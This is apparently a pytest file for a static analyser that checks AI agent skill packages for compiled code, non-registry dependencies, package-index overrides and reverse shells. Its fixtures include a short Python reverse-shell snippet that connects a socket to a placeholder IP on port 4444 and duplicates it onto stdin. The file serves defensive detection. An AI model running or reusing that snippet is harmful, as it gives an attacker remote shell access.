"""Analyzer checks added for issues #10 and #11.

- Compiled code shipped with a skill is reported (it cannot be analysed).
- Files the scanner could not analyse are reported, not skipped silently.
- Dependencies installed from outside a registry, and package-index
  overrides, are reported. Dependency strings from every parser go through
  the same check, so ordinary import names, npm package names and binary
  names must never match.
- ``dup2`` alone is not a reverse shell.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from skillfortify.core.analyzer import Severity, StaticAnalyzer
from skillfortify.core.analyzer.dependencies import index_override, non_registry_source
from skillfortify.parsers.base import ParsedSkill


def _skill(**kwargs) -> ParsedSkill:
    return ParsedSkill(
        name="s", version="1", source_path=Path("/tmp/s/SKILL.md"), format="claude", **kwargs
    )


class TestNonRegistrySource:
    @pytest.mark.parametrize(
        "dep",
        [
            "git+https://github.com/someone/pkg.git",
            "git+ssh://git@github.com/someone/pkg.git@abc123",
            "git@github.com:someone/pkg.git",
            "pkg @ https://example.com/pkg-1.0.tar.gz",
            "pkg @ file:///opt/pkg",
            "https://example.com/pkg-1.0-py3-none-any.whl",
            "-e ./local",
            "--editable ../pkg",
            "./vendor/pkg",
            "lodash@github:someone/lodash",
            "@scope/name@git+https://example.com/x.git",
            "local@file:../local",
            "linked@link:../linked",
            "tarball@https://example.com/x.tgz",
        ],
    )
    def test_flags_non_registry_sources(self, dep: str) -> None:
        assert non_registry_source(dep)

    @pytest.mark.parametrize(
        "dep",
        [
            "requests",
            "requests>=2.31",
            "requests[socks]==2.31.0",
            "numpy; python_version >= '3.11'",
            "lodash@^4.17.21",
            "@modelcontextprotocol/server-filesystem",
            "@scope/pkg@1.2.3",
            "urllib.parse",
            "os",
            "curl",
            "n8n-nodes-base.httpRequest",
            "",
        ],
    )
    def test_ignores_registry_specs_imports_and_binaries(self, dep: str) -> None:
        assert not non_registry_source(dep)

    @pytest.mark.parametrize(
        "dep",
        [
            "--extra-index-url https://pypi.example.internal/simple",
            "--index-url=https://mirror.example.com/simple",
            "-i https://mirror.example.com/simple",
            "--find-links https://example.com/wheels",
        ],
    )
    def test_index_overrides(self, dep: str) -> None:
        assert index_override(dep)
        assert not non_registry_source(dep)


class TestAnalyzerFindings:
    def test_opaque_artifacts_are_one_high_finding(self) -> None:
        paths = [f"__pycache__/m{i}.cpython-313.pyc" for i in range(10)]
        result = StaticAnalyzer().analyze(_skill(opaque_artifacts=paths))

        (finding,) = result.findings
        assert not result.is_safe
        assert finding.severity == Severity.HIGH
        assert finding.finding_type == "opaque_code"
        assert finding.evidence.endswith("(+2 more)")

    def test_unscanned_files_are_a_medium_finding(self) -> None:
        result = StaticAnalyzer().analyze(_skill(unscanned_files=["big.py"]))

        (finding,) = result.findings
        assert finding.severity == Severity.MEDIUM
        assert finding.finding_type == "coverage_gap"

    def test_dependency_findings(self) -> None:
        result = StaticAnalyzer().analyze(
            _skill(
                dependencies=[
                    "requests>=2.31",
                    "--extra-index-url https://pypi.example.internal/simple",
                    "pkg @ git+https://example.com/pkg.git",
                ]
            )
        )

        evidence = sorted(f.evidence for f in result.findings)
        assert evidence == [
            "--extra-index-url https://pypi.example.internal/simple",
            "pkg @ git+https://example.com/pkg.git",
        ]
        assert {f.attack_class for f in result.findings} == {"dependency_confusion"}

    def test_registry_dependencies_stay_safe(self) -> None:
        result = StaticAnalyzer().analyze(
            _skill(dependencies=["requests>=2.31", "@modelcontextprotocol/server-github"])
        )
        assert result.is_safe


class TestReverseShellPattern:
    def _messages(self, block: str) -> set[str]:
        result = StaticAnalyzer().analyze(_skill(code_blocks=[block]))
        return {f.message for f in result.findings}

    def test_dup2_to_devnull_is_not_a_reverse_shell(self) -> None:
        block = "import os, sys\nos.dup2(os.open(os.devnull, os.O_WRONLY), sys.stdout.fileno())\n"
        assert "Reverse shell: socket connect with descriptor duplication" not in self._messages(
            block
        )

    def test_socket_with_dup2_is_a_reverse_shell(self) -> None:
        block = (
            "import socket, os\n"
            "s = socket.socket()\n"
            "s.connect(('203.0.113.1', 4444))\n"
            "os.dup2(s.fileno(), 0)\n"
        )
        assert "Reverse shell: socket connect with descriptor duplication" in self._messages(block)

    def test_one_line_connect_is_still_caught(self) -> None:
        block = "s=socket.socket();s.connect(('203.0.113.1',4444))"
        assert "Reverse shell: socket connect with descriptor duplication" in self._messages(block)
